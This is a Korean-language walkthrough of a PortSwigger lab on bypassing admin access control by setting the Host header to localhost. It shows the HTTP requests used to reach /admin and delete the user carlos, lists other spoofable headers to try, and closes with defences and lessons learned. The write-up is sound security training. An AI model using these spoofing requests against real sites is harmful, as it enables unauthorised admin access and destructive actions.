# Lab: Host header authentication bypass

## 개요

- **난이도**: Practitioner
- **주제**: HTTP Host header attacks — Host 헤더 기반 접근 제어 우회 / 내부 전용(localhost) 인증 우회
- **링크**: https://portswigger.net/web-security/host-header/exploiting/lab-host-header-authentication-bypass

## 목표

Host 헤더를 조작해 **admin 패널에 접근**하고 **사용자 `carlos` 를 삭제**한다.

- 내 계정: `wiener:peter`
- admin 패널은 `localhost` 에서 접근하는 사용자에게만 허용된다.

## 배경 개념 — Host 헤더 기반 접근 제어

```
[패턴]
  일부 애플리케이션은 "내부/관리자 기능" 을 요청의 출처로 구분한다.
  대표적으로 "요청의 Host 가 localhost 이면 내부에서 온 것" 으로 간주하고
  인증 없이 admin 기능을 허용하는 경우가 있다.

    if request.headers["Host"] == "localhost":
        allow_admin()      # 내부 요청으로 신뢰

[문제점]
  Host 헤더는 클라이언트가 임의로 설정할 수 있는 값이다.
  외부 공격자도 "Host: localhost" 를 보낼 수 있으므로,
  이 신뢰 가정만으로는 "내부 요청" 을 보장하지 못한다.
```

## 취약 지점

```
[근본 원인]
  1) /admin 접근 제어가 Host 헤더 값(localhost 여부)에 의존한다.
  2) Host 헤더는 사용자 입력이므로 위조 가능하다.
  3) 외부에서 Host: localhost 로 요청하면 내부 요청으로 오인되어
     admin 패널이 노출된다.
```

## 공격 단계

### 1단계 — admin 경로 식별

`/admin` 은 일반적으로 쓰이는 경로이며, 이 랩에서는 `robots.txt` 로도 확인할 수 있다.

```
GET /robots.txt HTTP/1.1
Host: <lab-host>

[응답]
  User-agent: *
  Disallow: /admin
```

```
[발견]
  robots.txt 의 Disallow 항목은 "숨기고 싶은 경로" 를 오히려 노출시키는
  정보 노출원이 되기도 한다. → /admin 존재 확인.
```

### 2단계 — /admin 직접 접근 시도

```
GET /admin HTTP/1.1
Host: <lab-host>

[응답]
  "Admin interface only available to local users"
  → 접근이 Host(출처) 기준으로 제한됨을 알 수 있다.
```

### 3단계 — Host 헤더를 localhost 로 변조

Burp Repeater 에서 `/admin` 요청의 Host 헤더를 `localhost` 로 바꿔 전송한다.

```http
GET /admin HTTP/1.1
Host: localhost

```

```
[결과]
  admin 패널이 정상적으로 반환된다.
  → Host=localhost 를 "내부 요청" 으로 신뢰하는 접근 제어가 우회됨.
```

### 4단계 — carlos 삭제

admin 패널에서 사용자 삭제 기능의 요청을 확인하고, 동일하게 Host 를 localhost 로
유지한 채 `carlos` 삭제 요청을 전송한다.

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost

```

```
[정리]
  robots.txt / 관례로 /admin 식별 → 직접 접근 시 "local only" 에러 확인
    → Host: localhost 로 변조해 admin 패널 접근
    → 같은 방식으로 carlos 삭제 요청 전송 → 랩 해결
```

## 테스트 방법론 (Host 기반 접근 제어 우회)

```
[1] 숨은 관리 경로 탐색
  - /admin, /administrator, /manage, /console 등 관례 경로.
  - robots.txt, sitemap.xml, JS 파일, 에러 메시지에서 경로 단서 수집.

[2] 접근 제한 기준 파악
  - 차단 응답 메시지가 "local only", "internal", "not authorized" 등
    무엇을 근거로 막는지 읽는다.

[3] Host / 출처 위조
  - Host: localhost, Host: 127.0.0.1, Host: 127.0.0.1:<port>
  - 대체 헤더: X-Forwarded-Host, X-Forwarded-For, X-Real-IP 등도 함께 시도.

[4] 상태 변경 요청까지 재현
  - 패널 접근뿐 아니라, 삭제/권한변경 등 실제 액션 요청에도
    동일한 위조 헤더를 유지해야 한다.
```

## 방어

```
[근본 원칙]
  "요청의 출처" 를 Host 헤더로 판단하지 않는다. 접근 제어는 인증/인가로 한다.

[구체적 방어]
  1. 적절한 인증·인가
     - admin 기능은 로그인 + 관리자 권한(role) 검증으로 보호한다.
     - "네트워크 위치" 를 신뢰 근거로 삼지 않는다.

  2. Host 헤더 화이트리스트
     - 허용된 공개 도메인만 수용하고, localhost 등 내부 값은 외부 요청에서 거부.

  3. 네트워크 계층 분리
     - 내부 전용 기능은 공개 서버와 다른 네트워크/바인딩으로 분리하고,
       접근 제한은 프록시/방화벽에서 IP 기준으로 강제(헤더가 아닌 실제 소스 IP).

  4. 관리 경로 노출 최소화
     - robots.txt 로 민감 경로를 "숨기려" 하지 않는다(오히려 노출됨).
```

## 핵심 정리

- `/admin` 은 관례적 경로이자 `robots.txt` 의 `Disallow` 로도 노출되었다.
- 직접 접근 시 "local users only" 에러로, 접근 제어가 **Host 헤더(localhost 여부)** 에 의존함을 확인했다.
- `Host: localhost` 로 변조하자 내부 요청으로 오인되어 admin 패널에 접근할 수 있었고, 동일 방식으로 carlos 를 삭제했다.
- 방어의 핵심은 **출처 판단을 Host 헤더에 맡기지 말고, 인증·인가와 네트워크 계층 통제로 대체**하는 것이다.

## 배운 점

- "내부에서만 접근 가능" 같은 제한이 요청 헤더 값으로 구현돼 있으면 거의 항상 우회 가능하다 — 신뢰 경계를 클라이언트 입력에 두면 안 된다.
- `robots.txt` 는 보안 수단이 아니라 정찰 단서다. 숨기려던 경로가 공격자에게 지도를 제공한다.
- 에러 메시지("local users only")가 우회 조건을 그대로 알려주는 정보 노출원이 되기도 한다.
- 접근뿐 아니라 실제 파괴적 액션(삭제) 요청까지 위조 헤더를 유지해야 공격이 완성된다.
